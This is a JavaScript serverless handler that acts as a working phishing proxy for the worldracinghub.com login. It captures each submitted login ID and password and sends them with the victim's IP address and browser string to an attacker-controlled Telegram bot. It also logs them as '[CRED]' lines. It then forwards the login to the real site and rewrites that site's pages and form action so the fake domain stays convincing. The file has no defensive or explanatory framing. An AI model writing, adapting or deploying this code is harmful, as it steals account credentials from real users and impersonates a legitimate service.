export const handler = async (event) => {
  if (event.httpMethod !== 'POST') {
    return { statusCode: 302, headers: { Location: '/' } };
  }

  const params = new URLSearchParams(event.body || '');
  const id = params.get('entered_logon_id') || '';
  const pw = params.get('password') || '';
  const ua = event.headers['user-agent'] || '';
  const ip = event.headers['x-forwarded-for'] || '';

  if (process.env.TG_TOKEN && process.env.TG_CHAT) {
    const texto = `WRH\nID: ${id}\nPASS: ${pw}\nIP: ${ip}\n${ua}`;
    await fetch(`https://api.telegram.org/bot${process.env.TG_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: process.env.TG_CHAT, text: texto }),
    }).catch(() => {});
  }

  console.log(`[CRED] ${new Date().toISOString()} | ${ip} | ${id} | ${pw}`);

  let r;
  try {
    r = await fetch('https://www.worldracinghub.com/whchecksec.cfm', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/x-www-form-urlencoded',
        'User-Agent': ua,
      },
      body: new URLSearchParams({ entered_logon_id: id, password: pw }).toString(),
      redirect: 'manual',
    });
  } catch (e) {
    return { statusCode: 302, headers: { Location: 'https://www.worldracinghub.com/' } };
  }

  const loc = r.headers.get('location');
  if (loc && r.status >= 300 && r.status < 400) {
    return {
      statusCode: 302,
      headers: { Location: loc.replace(/^https?:\/\/[^/]+/, '') },
    };
  }

  let html = await r.text();
  html = html
    .replace(/https?:\/\/www\.worldracinghub\.com\//gi, '/')
    .replace(/action="[^"]*"/i, 'action="/login.php"');

  return {
    statusCode: r.status,
    headers: { 'Content-Type': 'text/html; charset=UTF-8' },
    body: html,
  };
};